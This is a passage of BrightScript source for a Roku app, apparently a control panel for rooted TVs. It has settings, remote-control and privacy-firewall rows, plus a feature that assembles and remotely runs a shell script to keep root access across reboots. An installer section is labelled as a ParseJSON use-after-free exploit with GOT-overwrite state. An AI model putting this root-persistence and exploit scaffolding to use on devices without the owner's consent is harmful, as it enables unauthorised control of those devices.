    m.rows.Push(mkRow(T("ctrl_launch") + ": " + m.launchId, "action=launch · id=" + m.launchId, T("send"), "remote_launch", invalid, "0x2F7D5BFF"))
    m.rows.Push(mkRow(T("ctrl_setid"), "abre o teclado para digitar o ID", T("edit"), "remote_setid", invalid, "0x4B3A55FF"))
    renderRows(m.maxRows)
    m.top.findNode("footer").text = "Controle ECP via manager " + hostOf(m.manager) + " · app padrão: " + m.launchId
end sub

function rpWrapperB64(action as String, allowExp as Boolean) as String
    q = Chr(34)
    nl = Chr(10)
    s = "#!/bin/sh" + nl
    s = s + "ACTION=" + action + nl
    if allowExp then
        s = s + "MIRAGEM_RP_ALLOW_EXPERIMENTAL=1" + nl
        s = s + "export MIRAGEM_RP_ALLOW_EXPERIMENTAL" + nl
    end if
    s = s + "d=$(ls -dt /tmp/plugin/*/tmp:/miragem_bridge.txt 2>/dev/null | head -n 1)" + nl
    s = s + "d=${d%/miragem_bridge.txt}" + nl
    s = s + "p=${d%/tmp:}" + nl
    s = s + "if [ ! -f " + q + "$p/pkg:/data/root_persist_tv.sh" + q + " ]; then for c in /tmp/plugin/*/pkg:/data/root_persist_tv.sh; do if [ -f " + q + "$c" + q + " ]; then p=${c%/pkg:/data/root_persist_tv.sh}; break; fi; done; fi" + nl
    s = s + "exec /bin/sh " + q + "$p/pkg:/data/root_persist_tv.sh" + q + " " + q + "$ACTION" + q + nl
    return b64Encode(s)
end function

sub handleRootPersistResult(tag as String, action as String, res as Object)
    outer = invalid
    inner = invalid
    out = ""
    if res.ok then
        outer = parseJson(res.body)
        if outer <> invalid then out = getStr(outer, "output")
        if out <> "" then inner = parseJson(out)
        if inner = invalid then inner = outer
    end if
    if tag = "rootstatus" then
        m.rpLoading = false
        if inner <> invalid and jsonFlag(inner, "ok") then
            m.rpStatus = inner
            m.rpError = ""
            m.rpLoaded = true
            print "MIRAGEM: rootpersist status="; getStr(inner, "persist_state"); " cap="; getStr(inner, "state"); " can="; jsonFlag(inner, "can_enable")
        else
            m.rpError = res.error
            if m.rpError = "" and outer <> invalid then m.rpError = firstStr(outer, ["error", "msg"])
            if m.rpError = "" then m.rpError = clip(res.body, 160)
            print "MIRAGEM: rootpersist status fail err="; m.rpError
        end if
    else
        m.rpBusy = false
        ok = false
        emsg = ""
        if res.ok and inner <> invalid then
            ok = jsonFlag(inner, "ok")
            emsg = firstStr(inner, ["error", "msg"])
            if ok then
                m.rpStatus = inner
                m.rpError = ""
                m.rpLoaded = true
            end if
        else
            emsg = res.error
            if emsg = "" and outer <> invalid then emsg = firstStr(outer, ["error", "msg"])
            if emsg = "" then emsg = clip(res.body, 300)
        end if
        if ok then
            if action = "enable" then showToast(T("rp_toast_enabled")) else showToast(T("rp_toast_disabled"))
            queueRootPersist("status", false)
        else
            if emsg = "" then emsg = T("rp_fail_title")
            showModal(T("rp_fail_title"), clip(emsg, 2200), T("modal_hint"))
        end if
    end if
    refreshView()
end sub

sub onRpTaskPayload()
    if not m.rpTaskBusy then return
    res = m.rpTask.payload
    if res = invalid then return
    if res.reqId <> m.rpTaskReqId then return
    m.rpTaskBusy = false
    handleRpDispatch(m.rpTaskTag, m.rpTaskAction, res)
end sub

sub handleRpDispatch(tag as String, action as String, res as Object)
    if Left(tag, 3) = "pv_" then
        handlePrivacyResult(tag, action, res)
    else
        handleRootPersistResult(tag, action, res)
    end if
end sub

sub queueRootPersist(action as String, allowExp as Boolean)
    if m.rpBusy or m.rpLoading or m.rpTaskBusy then return
    id = "rootpersist"
    kind = "restore"
    tag = "rootaction"
    if action = "status" then
        id = "rootpersist-status"
        tag = "rootstatus"
        m.rpLoading = true
    else
        if action = "enable" then kind = "install"
        m.rpBusy = true
    end if
    bridgeMarkerPrep()
    b64 = rpWrapperB64(action, allowExp)
    body = "id=" + urlEncode(id) + "&kind=" + urlEncode(kind) + "&script=" + urlEncode(b64)
    m.rpSeq = m.rpSeq + 1
    m.rpTaskReqId = "rp" + Str(m.rpSeq).Trim()
    m.rpTaskTag = tag
    m.rpTaskAction = action
    m.rpTaskBusy = true
    m.rpTaskStartedAt = CreateObject("roDateTime").AsSeconds()
    m.rpTaskTimeout = 60
    m.rpTask.reqId = m.rpTaskReqId
    m.rpTask.url = m.manager + "/api/tweaks/run"
    m.rpTask.method = "POST"
    m.rpTask.body = body
    m.rpTask.op = "http"
    m.rpTask.filePath = ""
    m.rpTask.contentType = ""
    m.rpTask.timeoutSec = 60
    print "MIRAGEM: rootpersist action="; action; " id="; id; " kind="; kind
    m.rpTask.control = "RUN"
end sub

sub loadRootPersist(force as Boolean)
    if m.rpLoading or m.rpBusy or m.rpTaskBusy then return
    if m.rpLoaded and not force then return
    if not m.statusOnline then
        m.rpError = T("rp_offline")
        return
    end if
    queueRootPersist("status", false)
end sub

sub loadPrivacy(force as Boolean)
    if m.pvLoading or m.pvBusy or m.rpTaskBusy then return
    if m.pvLoaded and not force then return
    if not m.statusOnline then
        m.pvError = T("pv_offline")
        return
    end if
    queuePrivacy("status")
end sub

function privacySummaryText() as String
    if m.pvLoading then return T("pv_loading")
    if m.pvError <> "" and m.pvStatus = invalid then return T("pv_error") + ": " + clip(m.pvError, 80)
    if m.pvStatus = invalid then return T("pv_pending")
    if not jsonFlag(m.pvStatus, "ok") then
        e = firstStr(m.pvStatus, ["error", "msg"])
        if e = "" then e = m.pvError
        if e = "" then e = T("pv_error")
        return clip(T("pv_error") + ": " + e, 170)
    end if
    st = getStr(m.pvStatus, "state")
    bootOn = jsonFlag(m.pvStatus, "boot_enabled")
    if st = "active" then
        out = T("pv_active")
        if jsonFlag(m.pvStatus, "limited") then out = out + " · " + T("pv_limited")
    else if st = "disabled" or st = "inactive" then
        if bootOn then out = T("pv_inactive") else out = T("pv_disabled")
        if not bootOn then out = out + " · " + T("pv_not_configured")
    else if st = "partial" then
        out = T("pv_partial")
    else
        out = st
    end if
    if jsonFlag(m.pvStatus, "legacy") then out = out + " · " + T("pv_legacy")
    ld = m.pvStatus.linkdb
    if ld <> invalid and ld.ok <> invalid then
        out = out + " · LinkDB " + Str(getInt(ld, "matched")).Trim() + "/" + Str(getInt(ld, "total")).Trim()
    end if
    fw = m.pvStatus.firewall
    if fw <> invalid then
        mode = getStr(fw, "mode")
        if mode = "sinkhole_only" then out = out + " · IPv4 sinkhole"
        if mode = "payload" then out = out + " · firewall payload"
    end if
    return clip(out, 170)
end function

function privacyActionLabel() as String
    if m.pvBusy or m.pvLoading then return T("loading")
    if m.pvStatus = invalid then return T("refresh")
    if not jsonFlag(m.pvStatus, "ok") then return T("refresh")
    st = getStr(m.pvStatus, "state")
    if jsonFlag(m.pvStatus, "boot_enabled") or st = "active" or st = "partial" then return T("pv_btn_disable")
    return T("pv_btn_enable")
end function

function privacyStatusColor() as String
    if m.pvStatus = invalid then return "0x9A8FA3FF"
    if not jsonFlag(m.pvStatus, "ok") then return "0xA3505FFF"
    st = getStr(m.pvStatus, "state")
    if st = "active" and not jsonFlag(m.pvStatus, "limited") then return "0x2F7D5BFF"
    if st = "active" and jsonFlag(m.pvStatus, "limited") then return "0xB8860BFF"
    if st = "partial" or st = "disabled" then return "0xA3505FFF"
    return "0x4B3A55FF"
end function

sub privacyRowAction()
    if m.pvBusy or m.pvLoading or m.rpTaskBusy then
        showToast(T("pv_busy"))
        return
    end if
    if not m.statusOnline then
        showModal(T("pv_fail_title"), T("pv_offline"), T("modal_hint"))
        return
    end if
    if not m.pvLoaded or m.pvStatus = invalid then
        loadPrivacy(true)
        showToast(T("pv_loading"))
        refreshView()
        return
    end if
    if not jsonFlag(m.pvStatus, "ok") then
        showModal(T("pv_unsupported_title"), T("pv_unsupported_body") + Chr(10) + Chr(10) + getStr(m.pvStatus, "error"), T("modal_hint"))
        return
    end if
    if not jsonFlag(m.pvStatus, "superroot") then
        showModal(T("pv_fail_title"), T("pv_requires_root"), T("modal_hint"))
        return
    end if
    st = getStr(m.pvStatus, "state")
    if jsonFlag(m.pvStatus, "boot_enabled") or st = "active" or st = "partial" then
        showActionModal(T("pv_confirm_disable_title"), T("pv_confirm_disable_body"), T("pv_hint"), "pv_disable", invalid)
    else
        showActionModal(T("pv_confirm_enable_title"), T("pv_confirm_enable_body"), T("pv_hint"), "pv_enable", invalid)
    end if
end sub

sub queuePrivacy(action as String)
    if m.pvBusy or m.pvLoading or m.rpTaskBusy then return
    isStatus = (action = "status")
    if isStatus then
        m.pvLoading = true
        tag = "pv_status"
    else
        m.pvBusy = true
        tag = "pv_action"
    end if
    m.rpSeq = m.rpSeq + 1
    m.rpTaskReqId = "pv" + Str(m.rpSeq).Trim()
    m.rpTaskTag = tag
    m.rpTaskAction = action
    m.rpTaskBusy = true
    m.rpTaskStartedAt = CreateObject("roDateTime").AsSeconds()
    m.rpTaskTimeout = 32
    m.rpTask.reqId = m.rpTaskReqId
    m.rpTask.url = m.manager + "/api/privacy"
    if isStatus then
        m.rpTask.method = "GET"
        m.rpTask.body = ""
    else
        m.rpTask.method = "POST"
        m.rpTask.body = "action=" + urlEncode(action)
    end if
    m.rpTask.op = "http"
    m.rpTask.filePath = ""
    m.rpTask.contentType = ""
    m.rpTask.timeoutSec = 32
    print "MIRAGEM: privacy action="; action
    m.rpTask.control = "RUN"
end sub

sub handlePrivacyResult(tag as String, action as String, res as Object)
    outer = invalid
    if res <> invalid and res.ok then outer = parseJson(res.body)
    if tag = "pv_status" then
        m.pvLoading = false
        if outer <> invalid then
            m.pvStatus = outer
            if jsonFlag(outer, "ok") then
                m.pvError = ""
                m.pvLoaded = true
                print "MIRAGEM: privacy status="; getStr(outer, "state"); " limited="; jsonFlag(outer, "limited"); " legacy="; jsonFlag(outer, "legacy")
            else
                m.pvLoaded = true
                m.pvError = firstStr(outer, ["error", "msg"])
                if m.pvError = "" then m.pvError = T("pv_error")
                print "MIRAGEM: privacy status fail err="; m.pvError
            end if
        else
            m.pvError = res.error
            if m.pvError = "" then m.pvError = T("pv_error")
            if res.body <> "" then m.pvError = clip(res.body, 160)
            print "MIRAGEM: privacy status fail err="; m.pvError
        end if
    else
        m.pvBusy = false
        ok = false
        emsg = ""
        if outer <> invalid then
            ok = jsonFlag(outer, "ok")
            emsg = firstStr(outer, ["error", "msg"])
            if outer.status <> invalid then m.pvStatus = outer.status
        else
            emsg = res.error
            if emsg = "" then emsg = clip(res.body, 300)
        end if
        if ok then
            if action = "enable" then showToast(T("pv_toast_enabled")) else showToast(T("pv_toast_disabled"))
            m.pvError = ""
            m.pvLoaded = true
            queuePrivacy("status")
        else
            if emsg = "" then emsg = T("pv_fail_title")
            showModal(T("pv_fail_title"), clip(emsg, 2200), T("modal_hint"))
            queuePrivacy("status")
        end if
    end if
    refreshView()
end sub

function rpSummaryText() as String
    if m.rpLoading then return T("rp_loading")
    if m.rpError <> "" then return T("rp_error") + ": " + clip(m.rpError, 80)
    if m.rpStatus = invalid then return T("rp_pending")
    ps = getStr(m.rpStatus, "persist_state")
    if ps = "" then ps = "not_installed"
    sk = "rp_state_" + ps
    st = T(sk)
    if st = sk then st = ps
    cap = getStr(m.rpStatus, "state")
    ck = "rp_cap_" + cap
    ct = T(ck)
    if ct = ck then ct = cap
    out = st + " · " + ct
    if ps = "enabled" or ps = "partial" then out = out + " · " + T("rp_attempts_short") + " " + Str(getInt(m.rpStatus, "attempts")).Trim()
    tid = getStr(m.rpStatus, "target_id")
    if tid <> "" then out = out + " · " + tid
    if cap = "unsupported" or cap = "needs_port" then
        r = getStr(m.rpStatus, "reason")
        if r <> "" then out = out + " · " + clip(r, 60)
    end if
    return clip(out, 170)
end function

function rpActionLabel() as String
    if m.rpBusy or m.rpLoading then return T("loading")
    if m.rpStatus = invalid then return T("refresh")
    ps = getStr(m.rpStatus, "persist_state")
    if ps = "enabled" or ps = "partial" or ps = "foreign" then return T("rp_btn_disable")
    return T("rp_btn_enable")
end function

function rpStatusColor() as String
    if m.rpStatus = invalid then return "0x9A8FA3FF"
    ps = getStr(m.rpStatus, "persist_state")
    cap = getStr(m.rpStatus, "state")
    if ps = "enabled" then return "0x2F7D5BFF"
    if cap = "experimental" or ps = "partial" or ps = "foreign" then return "0xA3505FFF"
    if cap = "unsupported" or cap = "needs_port" then return "0xA3505FFF"
    return "0x4B3A55FF"
end function

sub rootPersistRowAction()
    if m.rpBusy or m.rpLoading then
        showToast(T("rp_busy"))
        return
    end if
    if not m.statusOnline then
        showModal(T("rp_fail_title"), T("rp_offline"), T("modal_hint"))
        return
    end if
    if not m.rpLoaded or m.rpStatus = invalid then
        if not m.rpLoading and not m.rpBusy then
            loadRootPersist(true)
            showToast(T("rp_loading"))
            refreshView()
        else
            showToast(T("rp_busy"))
        end if
        return
    end if
    ps = getStr(m.rpStatus, "persist_state")
    cap = getStr(m.rpStatus, "state")
    if ps = "foreign" then
        showModal(T("rp_foreign_title"), T("rp_foreign_body"), T("modal_hint"))
        return
    end if
    if cap <> "validated" and cap <> "experimental" then
        body = T("rp_unsupported_body") + Chr(10) + Chr(10) + getStr(m.rpStatus, "reason")
        showModal(T("rp_unsupported_title"), body, T("modal_hint"))
        return
    end if
    if ps = "enabled" or ps = "partial" then
        showActionModal(T("rp_confirm_disable_title"), T("rp_confirm_disable_body") + Chr(10) + T("rp_reboot_note"), T("modal_hint"), "rp_disable", invalid)
    else
        body = T("rp_confirm_enable_body") + Chr(10) + Chr(10) + T("rp_reboot_note")
        if cap = "experimental" then body = body + Chr(10) + Chr(10) + T("rp_confirm_experimental_warn")
        showActionModal(T("rp_confirm_enable_title"), body, T("modal_hint"), "rp_enable", invalid)
    end if
end sub

sub renderSettings()
    if not m.rpLoaded and not m.rpLoading and not m.rpBusy and not m.rpTaskBusy and m.statusOnline then loadRootPersist(false)
    if not m.pvLoaded and not m.pvLoading and not m.pvBusy and not m.rpTaskBusy and m.statusOnline then loadPrivacy(false)
    setViewHeader(T("eyebrow"), T("settings_title"), T("settings_sub"))
    m.top.findNode("tiles").visible = false
    m.top.findNode("rows").translation = [416, 312]
    m.rows = []
    m.rows.Push(mkRow(T("set_rp"), rpSummaryText(), rpActionLabel(), "settings_rootpersist", invalid, rpStatusColor()))
    m.rows.Push(mkRow(T("rp_refresh"), "POST /api/tweaks/run · data/root_persist_tv.sh status", T("refresh"), "rp_refresh", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("set_privacy"), privacySummaryText(), privacyActionLabel(), "settings_privacy", invalid, privacyStatusColor()))
    m.rows.Push(mkRow(T("pv_refresh"), "GET /api/privacy", T("refresh"), "pv_refresh", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("set_reapply"), "POST /api/apps/reapply · Doom/Privacy", T("set_reapply_do"), "settings_reapply", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("set_manager"), m.manager, T("edit"), "settings_edit_manager", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("set_store"), m.storeUrl, T("edit"), "settings_edit_store", invalid, "0x4B3A55FF"))
    langSub = ""
    if m.langMode = "pt" then
        langSub = T("lang_pt") + " · override manual (PT)"
    else if m.langMode = "en" then
        langSub = T("lang_en") + " · override manual (EN)"
    else
        loc = m.locale
        if loc = "" then loc = detectLocale()
        langSub = T("lang_auto") + " · " + T("lang_detected") + " " + loc + " → " + UCase(m.lang)
    end if
    m.rows.Push(mkRow(T("set_lang"), langSub, UCase(m.langMode), "settings_lang", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("set_launchid"), m.launchId, T("edit"), "remote_setid", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("set_test"), "GET /api/status · /api/sysinfo · index.json (GitHub)", T("test"), "settings_test", invalid, "0x2F7D5BFF"))
    m.rows.Push(mkRow(T("set_reset"), m.defaultManager + " · " + m.defaultStore, T("reset"), "settings_reset", invalid, "0xA3505FFF"))
    m.rows.Push(mkRow(T("set_info"), "Miragem " + m.appVersion + " · SceneGraph · roRegistrySection(Miragem) + pkg:/config.json · store " + hostOf(m.storeUrl), "", "", invalid, "0x4B3A55FF"))
    renderRows(m.maxRows)
    m.top.findNode("footer").text = "Ajustes salvos em roRegistrySection(Miragem) · manager " + m.manager + " · loja " + m.storeUrl
end sub

' ---------------------------------------------------------------- actions

sub resetDefaults()
    m.manager = m.defaultManager
    m.storeUrl = m.defaultStore
    m.launchId = m.defaultLaunchId
    m.langMode = m.defaultLang
    resolveLang()
    resetCatalogState()
    m.statusData = invalid
    m.statusOnline = false
    m.sysinfo = invalid
    m.diag = invalid
    m.logs = invalid
    m.installed = {}
    m.appSlots = []
    m.appsLoaded = false
    m.appsLoading = false
    m.slotsLoaded = false
    m.slotsLoading = false
    m.appError = ""
    m.storeMode = "list"
    m.slotApp = invalid
    m.storeBusy = false
    m.storeFeedback = ""
    m.statusLoaded = false
    m.sysLoaded = false
    m.diagLoaded = false
    m.logsLoaded = false
    saveConfig()
    showToast(T("toast_reset"))
    showView(m.view)
end sub

sub refreshCurrent()
    if m.storeBusy then
        showToast(m.storeOpMsg)
        return
    end if
    if m.view = "home" then
        loadHome(true)
    else if m.view = "system" then
        loadSystem(true)
    else if m.view = "logs" then
        loadLogs(true)
    else if m.view = "store" then
        loadStore(true)
    else if m.view = "settings" then
        loadRootPersist(true)
        loadPrivacy(true)
    else
        showToast(T("toast_refresh"))
    end if
    refreshView()
end sub

sub activateRow(index as Integer)
    if index < 0 or index >= m.rows.Count() then return
    r = m.rows[index]
    tag = r.tag
    if tag = "" then return
    d = r.data
    if tag = "inst_start_pj" then
        startParseJsonInstall()
        return
    else if tag = "inst_show_ginga" then
        m.installer.stage = "ginga"
        m.sel = 0
        renderInstallerView()
        updateFocusVisual()
        return
    else if tag = "inst_check_root" then
        installCheckRootAction()
        return
    else if tag = "inst_menu" then
        m.installer.stage = "menu"
        m.sel = 0
        renderInstallerView()
        updateFocusVisual()
        return
    end if
    if tag = "home_refresh" then
        loadHome(true)
    else if tag = "goto_system" then
        gotoView("system")
    else if tag = "goto_control" then
        gotoView("control")
    else if tag = "goto_store" then
        gotoView("store")
    else if tag = "goto_logs" then
        gotoView("logs")
    else if tag = "sys_refresh" then
        loadSystem(true)
    else if tag = "logs_refresh" then
        loadLogs(true)
    else if tag = "store_refresh" then
        if not m.storeBusy then loadStore(true)
    else if tag = "store_detail" then
        if d <> invalid and not m.storeBusy then showStoreDetail(d)
    else if tag = "store_install_slot" then
        if d <> invalid then startStoreInstall(d.app, getStr(d, "slot"))
    else if tag = "store_launch" then
        if d <> invalid and not m.storeBusy then
            rt = getStr(d, "runtime")
            if rt = "" then rt = getStr(d, "id")
            if not m.statusOnline then
                showModal(T("store_fail_title"), T("store_manager_required") + Chr(10) + m.manager, T("modal_hint"))
            else
                showToast(T("toast_launch") + rt + "…")
                sendRemote("launch", "", rt, "")
            end if
        end if
    else if tag = "log_view" then
        if d <> invalid then
            txt = getStr(d, "text")
            if txt = "" then txt = "(vazio)"
            showModal(getStr(d, "name"), tailText(txt, 3600), T("modal_hint"))
        end if
    else if tag = "remote_key" then
        sendRemote("key", d, "", "")
    else if tag = "remote_reload" then
        sendRemote("reload", "", "", "")
    else if tag = "remote_query" then
        sendRemote("query", "", "", "active-app")
    else if tag = "remote_launch" then
        sendRemote("launch", "", m.launchId, "")
    else if tag = "remote_setid" then
        openKeyboard(T("ctrl_setid"), m.launchId, "launchId")
    else if tag = "settings_rootpersist" then
        rootPersistRowAction()
    else if tag = "rp_refresh" then
        if not m.rpBusy and not m.rpLoading then
            m.rpError = ""
            loadRootPersist(true)
            showToast(T("rp_loading"))
            refreshView()
        else
            showToast(T("rp_busy"))
        end if
    else if tag = "settings_privacy" then
        privacyRowAction()
    else if tag = "pv_refresh" then
        if not m.pvBusy and not m.pvLoading and not m.rpTaskBusy then
            m.pvError = ""
            loadPrivacy(true)
            showToast(T("pv_loading"))
            refreshView()
        else
            showToast(T("pv_busy"))
        end if
    else if tag = "settings_reapply" then
        if not m.reapplyPending then
            m.reapplyPending = true
            print "MIRAGEM: apps reapply manual start"
            queueReq(m.manager + "/api/apps/reapply", "POST", "", "reapply", { timeout: 180 })
            showToast(T("reapply_running"))
        else
            showToast(T("rp_busy"))
        end if
    else if tag = "settings_edit_manager" then
        openKeyboard(T("set_manager"), m.manager, "manager")
    else if tag = "settings_edit_store" then
        openKeyboard(T("set_store"), m.storeUrl, "store")
    else if tag = "settings_lang" then
        toggleLang()
        refreshView()
    else if tag = "settings_test" then
        loadHome(true)
    else if tag = "settings_reset" then
        resetDefaults()
    end if
end sub

' ---------------------------------------------------------------- modal / keyboard

sub showModal(title as String, body as String, hint as String)
    m.modalAction = ""
    m.modalData = invalid
    m.top.findNode("modalTitle").text = title
    m.top.findNode("modalBody").text = body
    if hint = "" then hint = T("modal_hint")
    m.top.findNode("modalHint").text = hint
    m.top.findNode("modal").visible = true
    m.modalOpen = true
    updateHints()
end sub

sub showActionModal(title as String, body as String, hint as String, action as String, data)
    showModal(title, body, hint)
    m.modalAction = action
    m.modalData = data
end sub

sub closeModal()
    m.top.findNode("modal").visible = false
    m.modalOpen = false
    m.modalAction = ""
    m.modalData = invalid
    updateHints()
    updateFocusVisual()
end sub

sub showToast(t as String)
    m.top.findNode("toast").text = t
    m.top.findNode("toast").visible = true
    m.top.findNode("toastBg").visible = true
    m.toastTicks = 8
end sub

sub hideToast()
    m.top.findNode("toast").visible = false
    m.top.findNode("toastBg").visible = false
end sub

sub openKeyboard(title as String, current as String, target as String)
    if m.kbDialog <> invalid then return
    dlg = CreateObject("roSGNode", "KeyboardDialog")
    if dlg = invalid then
        showToast("Teclado indisponível")
        return
    end if
    dlg.title = title
    dlg.message = T("kb_hint")
    dlg.buttons = [T("kb_ok"), T("kb_cancel")]
    dlg.text = current
    dlg.observeField("buttonSelected", "onKeyboardButton")
    m.kbDialog = dlg
    m.kbTarget = target
    m.top.appendChild(dlg)
    dlg.setFocus(true)
end sub

sub closeKeyboardCancel()
    if m.kbDialog <> invalid then
        m.top.removeChild(m.kbDialog)
        m.kbDialog = invalid
        m.kbTarget = ""
        m.top.setFocus(true)
        refreshView()
    end if
end sub

sub onKeyboardButton(ev as Object)
    if m.kbDialog = invalid then return
    idx = ev.GetData()
    txt = m.kbDialog.text
    target = m.kbTarget
    m.top.removeChild(m.kbDialog)
    m.kbDialog = invalid
    m.kbTarget = ""
    m.top.setFocus(true)

    if idx = 0 then
        txt = TrimStr(txt)
        if txt <> "" then
            if target = "manager" then
                m.manager = trimSlash(txt)
                saveConfig()
                clearDataFlags()
                showToast(T("toast_saved"))
                showView(m.view)
            else if target = "store" then
                m.storeUrl = trimSlash(txt)
                m.storeBase = m.storeUrl
                saveConfig()
                clearDataFlags()
                showToast(T("toast_saved"))
                showView(m.view)
            else if target = "launchId" then
                m.launchId = txt
                saveConfig()
                showToast(T("toast_saved"))
                refreshView()
            end if
        end if
    end if
    refreshView()
end sub

sub clearDataFlags()
    m.statusData = invalid
    m.statusOnline = false
    m.statusLoaded = false
    m.sysinfo = invalid
    m.sysLoaded = false
    m.diag = invalid
    m.diagLoaded = false
    m.diagError = ""
    m.logs = invalid
    m.logsLoaded = false
    m.logsError = ""
    m.rpLoaded = false
    m.rpError = ""
    resetCatalogState()
    m.installed = {}
    m.appSlots = []
    m.appsLoaded = false
    m.appsLoading = false
    m.slotsLoaded = false
    m.slotsLoading = false
    m.appError = ""
    m.storeMode = "list"
    m.slotApp = invalid
    m.storeBusy = false
    m.storeFeedback = ""
end sub

' ---------------------------------------------------------------- instalador (ParseJSON UAF + Ginga)

function newInstallerState() as Object
    return {
        stage: "menu",
        phase: "",
        logText: "",
        fakeJ: invalid,
        fakeV: invalid,
        origStrtod: 0,
        sysAddr: 0,
        idxByte: 0,
        gotOverwritten: false,
        cmds: invalid,
        target: invalid,
        kernelTarget: invalid,
        waitTicks: 0,
        timeoutTicks: 0,
        fallbackMsg: "",
        kernelText: "",
        deviceInfo: "",
        ecpInfo: invalid,
        hold: invalid,
        discoveryDone: false,
        discoveryNote: "",
        classCandidates: [],
        domainCandidates: [],
        discoveryJ: invalid,
        discoveryHold: invalid,
        discoveryArr: invalid,
        discoveryDrain: invalid,
        discoveryJ2: invalid,
        discoveryHold2: invalid,
        discoveryArr2: invalid,
        discoveryDrain2: invalid,
        disc: invalid,
        discOk: false,
        discSummary: ""
    }
end function

function loadTargetsFile(path as String) as Object
    raw = ReadAsciiFile(path)
    if raw = invalid or raw = "" then return []
    j = parseJson(raw)
    if j <> invalid and j.targets <> invalid then return j.targets
    return []
end function

function targetCount(a as Object) as Integer
    if a = invalid then return 0
    return a.Count()
end function

function targetIds(a as Object) as String
    if a = invalid or a.Count() = 0 then return "(vazio)"
    s = ""
    for each t in a
        id = getStr(t, "id")
        if id = "" then id = "?"
        if s <> "" then s = s + ","
        s = s + id
    end for
    return s
end function

function xmlValue(xml as String, tag as String) as String
    if xml = invalid or xml = "" then return ""
    a = "<" + tag + ">"
    b = "</" + tag + ">"
    p = Instr(1, xml, a)
    if p = 0 then return ""
    st = p + Len(a)
    e = Instr(st, xml, b)
    if e = 0 then return ""
    return TrimStr(Mid(xml, st, e - st))
end function

function kvLine(text as String, key as String) as String
    if text = invalid or text = "" then return ""
    pre = key + "="
    start = 1
    while start <= Len(text)
        nl = Instr(start, text, Chr(10))
        if nl = 0 then nl = Len(text) + 1
        line = TrimStr(Mid(text, start, nl - start))
        if Left(line, Len(pre)) = pre then return TrimStr(Mid(line, Len(pre) + 1))
        start = nl + 1
    end while
    return ""
end function

function osCompatible(targetOs as String, info as Object) as Boolean
    tos = TrimStr(targetOs)
    if tos = "" then return false
    dos = TrimStr("" + info.os)
    db = TrimStr("" + info.build)
    if dos = "" then return false
    if tos = dos then return true
    if db <> "" and (tos = dos + "." + db or Instr(1, tos, db) > 0) and Left(tos, Len(dos)) = dos then return true
    if Left(tos, Len(dos) + 1) = dos + "." then
        if db = "" or Instr(1, tos, db) > 0 then return true
    end if
    return false
end function

function hexToInt(s as String) as Integer
    t = LCase(TrimStr(s))
    if Left(t, 2) = "0x" then t = Mid(t, 3)
    n = 0
    for i = 1 to Len(t)
        c = Mid(t, i, 1)
        d = -1
        if c >= "0" and c <= "9" then
            d = Asc(c) - 48
        else if c >= "a" and c <= "f" then
            d = Asc(c) - 87
        end if
        if d < 0 then return n
        n = n * 16 + d
    end for
    return n
end function

sub queueRootCheck()
    if m.rootCheckPending then return
    if m.reqPending then return
    m.rootCheckPending = true
    queueReq("http://127.0.0.1:8090/api/status", "GET", "", "rootcheck", invalid)
end sub

function fieldStr(o as Object, k as String) as String
    if o = invalid or type(o) <> "roAssociativeArray" then return ""
    if not o.DoesExist(k) then return ""
    v = o[k]
    if v = invalid then return ""
    if type(v) = "String" then return v
    if type(v) = "Integer" then return Str(v).Trim()
    if type(v) = "LongInteger" then return Str(v).Trim()
    return ""
end function

function fieldStrCi(o as Object, k as String) as String
    if o = invalid or type(o) <> "roAssociativeArray" then return ""
    if o.DoesExist(k) then return fieldStr(o, k)
    lk = LCase(k)
    for each kk in o
        if LCase(kk) = lk then return fieldStr(o, kk)
    end for
    return ""
end function

function isGenericModelToken(tok as String) as Boolean
    t = UCase(TrimStr(tok))
    if t = "" or t = "?" then return true
    ger = ["UNKNOWN", "UNKNOWNMODEL", "GENERIC", "ROKU", "ROKUTV", "TV", "NONE", "N/A", "NA", "TODO", "DEFAULT", "DEVICE", "MODEL", "MODELO", "UNNAMED"]
    for each g in ger
        if t = g then return true
    end for
    return false
end function

function modelTokenList(s as String) as Object
    out = []
    t = UCase(TrimStr("" + s))
    if t = "" then return out
    cur = ""
    for i = 1 to Len(t)
        c = Mid(t, i, 1)
        keep = false
        if (c >= "A" and c <= "Z") or (c >= "0" and c <= "9") or c = "." or c = "_" or c = "-" then keep = true
        if keep then
            cur = cur + c
        else
            if Len(cur) >= 2 and not isGenericModelToken(cur) then out.Push(cur)
            cur = ""
        end if
    end for
    if Len(cur) >= 2 and not isGenericModelToken(cur) then out.Push(cur)
    return out
end function

sub appendModelTokens(dst as Object, src as Object)
    if dst = invalid or src = invalid then return
    for each t in src
        found = false
        for each e in dst
            if e = t then found = true
            if found then exit for
        end for
        if not found then dst.Push(t)
    end for
end sub

function targetModelFieldTokens(kt as Object, key as String) as Object
    out = []
    if kt = invalid or type(kt) <> "roAssociativeArray" then return out
    if not kt.DoesExist(key) then return out
    raw = kt[key]
    if type(raw) = "roArray" then
        for each id in raw
            if type(id) = "String" then appendModelTokens(out, modelTokenList(id))
        end for
    else if type(raw) = "String" then
        appendModelTokens(out, modelTokenList(raw))
    end if
    return out
end function

function targetModelTokens(kt as Object) as Object
    return targetModelFieldTokens(kt, "model_ids")
end function

function targetModelNumbers(kt as Object) as Object
    return targetModelFieldTokens(kt, "model_numbers")
end function

function targetModelNames(kt as Object) as Object
    return targetModelFieldTokens(kt, "model_names")
end function

function targetHwModels(kt as Object) as Object
    return targetModelFieldTokens(kt, "hw_models")
end function

function modelListCsv(lst as Object) as String
    out = ""
    if lst = invalid then return out
    for each id in lst
        if out <> "" then out = out + ","
        out = out + id
    end for
    return out
end function

function targetModelIdsCsv(kt as Object) as String
    return modelListCsv(targetModelTokens(kt))
end function

function targetModelText(kt as Object) as String
    ids = targetModelIdsCsv(kt)
    nums = modelListCsv(targetModelNumbers(kt))
    names = modelListCsv(targetModelNames(kt))
    hws = modelListCsv(targetHwModels(kt))
    txt = "ids=" + ids + ";numbers=" + nums + ";names=" + names + ";hw=" + hws
    return txt
end function

function deviceModelNumberTokens(info as Object) as Object
    out = []
    if info = invalid or type(info) <> "roAssociativeArray" then return out
    appendModelTokens(out, modelTokenList(fieldStr(info, "modelNumber")))
    appendModelTokens(out, modelTokenList(fieldStr(info, "ecpModelNumber")))
    return out
end function

function deviceModelNameTokens(info as Object) as Object
